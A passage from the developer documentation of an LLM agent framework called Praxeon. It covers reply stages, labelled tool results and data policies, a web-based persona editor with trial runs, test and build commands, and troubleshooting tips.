not seen. The `:answer` event of that agent has `:withheld` as its `:text`, here and in a trace.

Tool results, and the arguments in `:tool-call` events, are not replies, and no stage sees them. An observer
an app writes should leave the arguments out while `(praxeon/actor:reply-held-back-p)` is true if it shows
events to the reader.

A `:chain` passed to `run-turn-through` runs inside the agent's own stages, and the history has the text after
both. For an agent with no such stage of its own, a chain changes only what `run-turn-through` returns: the
history and the events have the model's text. So put a check that must always hold on the agent.

A `:responder` can also change what the reader is shown. `praxeon/web` then keeps what it showed under
`:shown` on the message, for a conversation reopened from that history, and the model is still sent its own
text. An app that runs something else as the agent's turn puts the stages around it with
`praxeon/actor:run-with-stages`.

`praxeon/assistant` does that for a persona's turn on an agent backend, such as the Claude Code CLI. The
stages see the message before the backend does and the reply before the page does, and no draft is shown. The
backend keeps its own conversation, though, and a stage cannot change that: in the next turn the model still
has the reply as it wrote it.

### Labelled tool results

A tool whose result may not go to every provider says what kind of data it is:

```lisp
(actor:register-means agent "records" "Look up a record."
                      (lambda (args) (actor:labelled-result (find-record args) :records)))
```

An agent with a data policy (`make-agent`'s `:data-policy`, which `persona-agent` sets) replaces a result the
policy refuses by a note, in the request only, and emits `:result-withheld`. The label stays with the result:
in the history, in a held turn, when `read-result` or `read-observed-messages` reads it back, and in the
answer of an agent that was called as a means. A thread's observer is never given a labelled result of such an
agent. An app that writes the history to its own storage must keep each tool result's `:labels`.

The policy covers tool results. What a model wrote after reading one is ordinary text, so after a user changes
provider, the new one is sent the earlier answers. Start a new conversation when that matters.

### Pages to edit them

`praxeon/persona-ui` is an editor an app puts in its own pages: a list of the personas and teams, and for
each a form, a copy, and a way back to the shipped definition. The app writes the page around it:

```lisp
(asdf:load-system "praxeon/persona-ui")

(defparameter *editor*
  (praxeon/persona-ui:make-persona-editor
   :prefix "/settings/personas"
   :library (lambda (env) (library-of (signed-in-user env)))      ; or one library for everyone
   :caller (lambda (env)                                          ; NIL is answered 403
             (let ((user (signed-in-user env)))
               (cond ((null user) nil) ((operator-p user) :operator) (t :user))))
   :layout (lambda (env title contents)                           ; the whole page, as a string
             (my-page env title contents))                        ; CONTENTS writes into spinneret:*html*
   :locales '(("en" "English") ("ru" "Русский"))                  ; the default one first
   :means '(("search" "Search the web") ("read-document" "Read a document"))
   :corpora '(("style-guide" "The style guide"))
   :rules *house-rules* :budget 2000))

(praxeon/persona-ui:wrap-editor *editor* my-app)                  ; or EDITOR-APP, to route it yourself
```

The page needs the stylesheets `(hyperion/assets:url :bulma)` and `(hyperion/assets:url :kit)`. The pages are
links and forms, and need no script.

- **Give each user a library of their own when the app has accounts.** With one library for everyone, each
  user sees the personas the others wrote and can change them. A user's library has the shipped
  personas and a store that holds only that user's: a table of their own (`:table` of
  `make-db-persona-store`), or the app's own store, over rows that name their user.
- **Who may change what.** An operator may change everything. A user may change a persona whose owner is
  `user`, and a team written in the app that has no member hidden from them. They may copy any they can see,
  and the copy is theirs. Pass `:may-edit`, a function of the env and the definition, and `:may-create`, a
  function of the env, for other rules.
- **Locked fields.** A user cannot change `:visibility`, `:owner` or `:model`, and the form does not show them.
  `:locked` is the list. The editor ignores a value posted for one.
- **An operator's persona is hidden from users** in the list, in its own page, which answers 404, and in the
  findings. A team that has one shows how many members are hidden, and a user's copy of it leaves them out.
  The reason is the team's brief, which is part of each member's instructions: a user who could write it for
  an operator's persona could direct a persona whose tools the user's own do not have. A `:may-edit` that lets
  a user change such a team gives them that, and the hidden members stay in it.
- **What stops a save** is a blocking finding of `check-persona` or `check-team`, shown next to its field;
  the draft stays in the form. Advisories are shown after the save. A tool that the persona has and the app
  no longer offers is a blocking finding, and the form lists it until it is cleared. No tool ticked means no
  tools.
- **Two people at once.** When somebody else has saved since the form was opened, the answer is 409 with the
  draft and a message, and saving again replaces their change. This holds within one process: two processes
  that save at the same moment are not compared.
- **Other languages.** `:labels` is a plist of the page's text, with the keys of
  `praxeon/persona-ui:*default-labels*`, and `:finding-text` a function from a finding to its text. `:locale`, a
  function of the env, chooses the language of the titles in the list.
- **Posts from another site** are refused by their `Sec-Fetch-Site` or `Origin` header, and each form carries the
  token of `hyperion/csrf:wrap-csrf` when the app uses it. A proxy in front must pass the `Host` header on.

`praxeon/examples/persona-editor` is an app with the editor in it, and with a team of three personas in files.

### Try a persona before it is saved

A persona's `samples` are prompts a user would write. With `:trial`, the editor's form has a button that runs
them against the draft:

```lisp
(praxeon/persona-ui:make-persona-editor
 ;; ... as above, and:
 :person (lambda (env) (user-id (signed-in-user env)))     ; whose trial it is; required when LIBRARY is a function
 :trial (lambda (env draft)                                ; plan-trial's arguments, or NIL for no model
          (declare (ignore draft))
          (list :resolver (lambda (persona context) (provider-for (signed-in-user env)))
                :policy :hosted :consent #'consented-p
                :means #'register-app-tools
                :safe-means '("search" "read-document"))))
```

- **Nothing runs until the person starts it.** The button opens a page that says which model it is, whether it
  runs on this computer, and the most calls and tokens the trial can use. When the model may cost something,
  they must also tick a box that says they agree, and the server refuses to start without it. Every model
  not known to run on this machine counts as one that may cost something; pass `:charges nil` for a server of
  your own.
- **The trial runs on the provider of the plan.** The resolver is called once, when the plan is made, so a
  setting that changes afterwards does not send the draft to a model the person was not shown.
- **A tool runs only when `:safe-means` names it.** The model is offered the others too, and a call of one is
  recorded and answered with "not run". Name only tools that read. A tool that calls a model itself spends tokens
  that the trial does not count.
- **Each sample is a conversation of its own, and nothing is stored.** The agent is built with `persona-agent`,
  so the app's rules come first and a caller cannot try a persona they may not see.
- **Limits.** By default, five samples, four model calls for each, and `praxeon/llm:*default-max-tokens*` for each
  reply; `:max-samples`, `:max-steps` and `:max-tokens` change them. A model that reasons before it answers uses
  part of that limit for it, so a small one can leave no reply. The trial has a ledger of its own, so
  an app that limits what its users spend does two things: it returns NIL from `:trial` when the user has nothing
  left, and it passes `:on-end`, a function of the result, to add `trial-result-tokens` to what the user has used.
- **The app's rules.** One more call asks the model whether the persona contradicts them, and the page shows what
  it says as an opinion. It does not stop a save. A small model may not finish, and the page then says that the
  persona was not compared. `:check-rules nil` leaves it out.
- **In one process.** The drafts and the results are kept in memory for an hour, up to 100 of them, and four
  trials run at once in one editor, two of them for one `:person`. Behind several processes, a person's requests must reach the same one.
- **Personas only.** A team's form has no such button, and a persona is tried without a team's brief.

Without the editor, `(praxeon/persona:plan-trial persona ...)` gives the plan and `run-trial` runs it. The app
shows the plan and asks; `run-trial` does not.

The ledger that `persona-agent` needs can come from a grant the app makes in its own process:
`(praxeon/ceiling:make-ledger (praxeon/ceiling:local-grant "ann" :tokens 50000 :calls 20))`.

## 18. Run the tests

Network-free (uses a scripted provider, no API key needed):

```lisp
(ql:quickload :praxeon/tests)     ; pulls fiveam
(asdf:test-system :praxeon)       ; runs the fiveam suite
```

## Building (`cons` targets)

> A root `cons.lisp` build spec drives these tasks; run `cons <target>` from the
> framework's directory (bare `cons` lists them). This replaced the top-level
> `Makefile`, which has been removed.

The build spec ties the pieces together (bare `cons` lists everything):

```sh
cons check      # compile + test (the quick cycle)
cons elise      # build a standalone bin/elise executable (no SBCL needed to run it)
cons paper      # compile paper/main.pdf
cons all        # system + tests + binary + paper
cons run        # run Elise interactively in the CLI (dev; no build)
cons serve      # run Elise as a web app on :8080 (dev; no build)
```

(To clean up, remove `bin/` and the paper artifacts manually — there's no clean
target yet.)

`bin/elise` reads its provider config from the environment or a `.env` in the
directory you run it from, so you can drop it on your `PATH` and run `elise`
anywhere.

## Troubleshooting

- **`Heap exhausted, game over.`** on the first load — compiling Coalton from
  source needs more than SBCL's 1 GB default heap. Start SBCL with a bigger heap:
  `sbcl --dynamic-space-size 4096`. The repo-root `bootstrap.lisp`, the `cons`
  targets, and `scripts/setup.sh` already do this (override via
  `PRAXEON_DYNAMIC_SPACE_SIZE`); only a hand-started bare `sbcl` misses it. Once
  Coalton is compiled and cached, later loads are cheap.
- **`no LLM impl registered for PRAXEON_LLM_IMPL=…`** — the impl value is
  unrecognized. Valid: `anthropic`, `openai`, `ollama`, `openrouter`.
- **HTTP 400 (with a body)** — the error now includes the provider's response
  body; read it. Common causes: a bad model id, or no credits.
- **`Your credit balance is too low`** — add API credits to the org your key
  belongs to (Anthropic Console → **Plans & Billing**). A Pro/Max **subscription
  does not fund the raw API**; only prepaid API credits do.
- **Elise has no provider / `.env` isn't read** — you didn't start SBCL from the
  repo root. Either `cd` there first, or run
  `(praxeon/config:load-dotenv :path "/abs/path/.env")` before `make-elise`.
- **`Bug in readtable iterators or concurrent access?` on load** — an
  `fset` / `named-readtables` incompatibility, typically from the **Ultralisp**
  dist on a very new SBCL. Fix: disable Ultralisp
  (`(ql-dist:disable (ql-dist:find-dist "ultralisp"))`), update the Quicklisp
  dist, and clear stale fasls (`rm -rf ~/.cache/common-lisp/`).

## See also

- `docs/editor-setup.md` — VS Code / Neovim / Emacs + SBCL REPL wiring (the
  closest thing to a rich, Rebel-Readline-style REPL).
- `docs/roadmap.md` — where Praxeon is headed.
- `README.md` — the thesis and architecture.
